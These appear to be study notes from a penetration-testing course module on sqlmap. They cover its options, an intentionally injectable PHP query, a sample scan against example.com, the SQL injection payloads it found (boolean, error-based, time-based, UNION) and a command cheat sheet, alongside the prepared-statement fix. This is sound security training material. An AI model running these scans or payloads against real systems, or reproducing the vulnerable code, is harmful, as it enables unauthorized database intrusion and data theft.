# Getting Started with SQLMap

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Getting Started

## 1. Help Messages

SQLMap has **two levels** of help:

| Switch | Shows |
|---|---|
| `-h` | **Basic** listing: basic options and switches, enough for most cases |
| `-hh` | **Advanced** listing: all options and switches |

```bash
sqlmap -h
sqlmap -hh
```

- The official manual is the **project's wiki** on GitHub, so check it for details.

### Common general options

| Option | Purpose |
|---|---|
| `-h, --help` | Basic help |
| `-hh` | Advanced help |
| `--version` | Show version number |
| `-v VERBOSE` | Verbosity level **0–6** (default **1**) |

### Target options (at least one required)

| Option | Purpose |
|---|---|
| `-u URL` | Target URL, e.g. `"http://www.site.com/vuln.php?id=1"` |
| `-d DIRECT` | Connection string for **direct database connection** |
| `-l LOGFILE` | Parse targets from a **Burp or WebScarab** proxy log |
| `-m BULKFILE` | Scan **multiple targets** from a text file |
| `-r REQUESTFILE` | Load a full **HTTP request from a file** |
| `-g GOOGLEDORK` | Process Google dork results as target URLs |
| `-c CONFIGFILE` | Load options from a configuration **INI file** |

### Request options (how to connect to the target)

| Option | Purpose |
|---|---|
| `-A AGENT` | HTTP **User-Agent** header value |
| `-H HEADER` | Extra header, e.g. `"X-Forwarded-For: 127.0.0.1"` |
| `--method=METHOD` | Force an HTTP method, e.g. `PUT` |
| `--data=DATA` | Data string sent via **POST**, e.g. `"id=1"` |
| `--param-del=` | Character used to split parameter values, e.g. `&` |
| `--cookie=COOKIE` | Cookie header value, e.g. `"PHPSESSID=a8d127e.."` |
| `--cookie-del=` | Character used to split cookie values, e.g. `;` |

## 2. Basic Scenario

**Setup:** a web page takes user input via a **GET parameter** (e.g. `id`). The tester wants to:
1. Check whether it is SQLi vulnerable
2. Exploit it and retrieve as much data as possible from the back-end DB
3. Possibly access the file system and execute OS commands

### Vulnerable PHP code

```php
$link = mysqli_connect($host, $username, $password, $database, 3306);
$sql = "SELECT * FROM users WHERE id = " . $_GET["id"] . " LIMIT 0, 1";
$result = mysqli_query($link, $sql);
if (!$result)
    die("<b>SQL error:</b> ". mysqli_error($link) . "<br>\n");
```

**Why it's vulnerable:**
- `$_GET["id"]` is concatenated **directly** into the query with no sanitisation or parameterisation
- The injected input becomes part of the SQL statement itself

**Error reporting is enabled** (`mysqli_error()` printed in the response):
- DB errors show up in the page when the query breaks
- This makes **manual detection easy**: tamper with the parameter and look for SQL errors
- It also enables **error-based SQLi**

## 3. Running SQLMap on the Example

```bash
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch
```

- `-u` = target URL
- `--batch` = **skip all prompts** and automatically choose the **default** answer

## 4. Understanding the Output (Step by Step)

### 4.1 Pre-injection checks

1. `testing connection to the target URL`
2. `testing if the target URL content is stable`
3. `testing if GET parameter 'id' is dynamic`
4. **Heuristic (basic) test:** parameter *might be injectable* (possible DBMS: MySQL)
5. **Heuristic (XSS) test:** parameter *might be vulnerable to XSS*, a bonus finding
6. `testing for SQL injection on GET parameter 'id'`

### 4.2 Prompts (auto-answered by `--batch`)

| Prompt | Default | Meaning |
|---|---|---|
| Back-end DBMS looks like MySQL. Skip payloads for other DBMSes? | **Y** | Only test MySQL payloads (faster) |
| Include all MySQL tests extending provided **level (1)** and **risk (1)**? | **Y** | Run extra MySQL-specific tests beyond the default level/risk |
| Parameter is vulnerable. Keep testing other parameters? | **N** | Stop after the first injectable parameter |

### 4.3 Techniques tested and found

| Order | Technique | Result |
|---|---|---|
| 1 | Boolean-based blind (`AND` / WHERE or HAVING) | Injectable (using `--string="luther"`) |
| 2 | Generic inline queries | Tested |
| 3 | Error-based (BIGINT UNSIGNED, then FLOOR) | Injectable (FLOOR variant) |
| 4 | MySQL inline queries | Tested |
| 5 | Stacked queries (comment) | Tested |
| 6 | Time-based blind (`SLEEP`) | Injectable |
| 7 | UNION query (NULL), 1 to 20 columns | Injectable, **3 columns** found |

**Things to notice in the log:**
- `reflective value(s) found and filtering out`: SQLMap filters out reflected input so it doesn't distort comparisons
- `time-based comparison requires larger statistical model`: SQLMap calibrates response times before time-based tests
- Once one technique is found, SQLMap **automatically extends UNION test ranges**
- `'ORDER BY' technique appears to be usable`: speeds up finding the **number of columns**

### 4.4 Final result: injection point summary

```
Parameter: id (GET)
    Type: boolean-based blind
    Payload: id=1 AND 8814=8814

    Type: error-based
    Payload: id=1 AND (SELECT 7744 FROM(SELECT COUNT(*),CONCAT(...),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)

    Type: time-based blind
    Payload: id=1 AND (SELECT 3669 FROM (SELECT(SLEEP(5)))TIxJ)

    Type: UNION query
    Payload: id=1 UNION ALL SELECT NULL,NULL,CONCAT(...)-- -
```

- Found with only **46 HTTP requests**
- Fingerprint: **PHP 5.2.6, Apache 2.2.9, MySQL >= 5.0**
- Output saved under `/home/user/.sqlmap/output/www.example.com`

## 5. Key Takeaways

- Start with `-h` for common options; use `-hh` when you need everything
- Only **one** target option is required (`-u`, `-r`, `-l`, `-m`, `-d`, `-g`, `-c`)
- Use `-r` with a saved request file for **POST requests, cookies, custom headers**, etc.
- `--batch` = no prompts, so it's good for quick runs and scripts
- SQLMap can identify **multiple** valid techniques on the same parameter
- Verbose error messages in the response make detection (manual and automated) much easier
- The payload summary shows exactly **what worked**, which is useful for manual follow-up and reporting
- The vulnerable pattern is **string concatenation of user input into SQL**
- Fix: use **prepared statements / parameterised queries**

## 6. Command Cheat Sheet

```bash
# Basic scan, no prompts
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch

# Help
sqlmap -h
sqlmap -hh

# Higher verbosity (0-6)
sqlmap -u "<URL>" -v 3

# POST data
sqlmap -u "http://www.example.com/login.php" --data="id=1"

# With a cookie
sqlmap -u "<URL>" --cookie="PHPSESSID=<value>"

# Custom header
sqlmap -u "<URL>" -H "X-Forwarded-For: 127.0.0.1"

# Request loaded from a file (e.g. saved from Burp)
sqlmap -r request.txt

# Multiple targets from a file
sqlmap -m targets.txt
```

## 7. To Revisit / Practice

- [ ] Read through the full `-hh` output, group by category (Target, Request, Injection, etc.)
- [ ] Run the basic scan on a lab target **without** `--batch` and answer the prompts manually
- [ ] Try `-r` with a request captured in Burp
- [ ] Practice with `-v 1` to `-v 6` and see what extra detail shows up
- [ ] Understand **level** and **risk** (they were mentioned in the prompts)
- [ ] Write the prepared-statement version of the vulnerable PHP code
- [ ] Read the SQLMap wiki on GitHub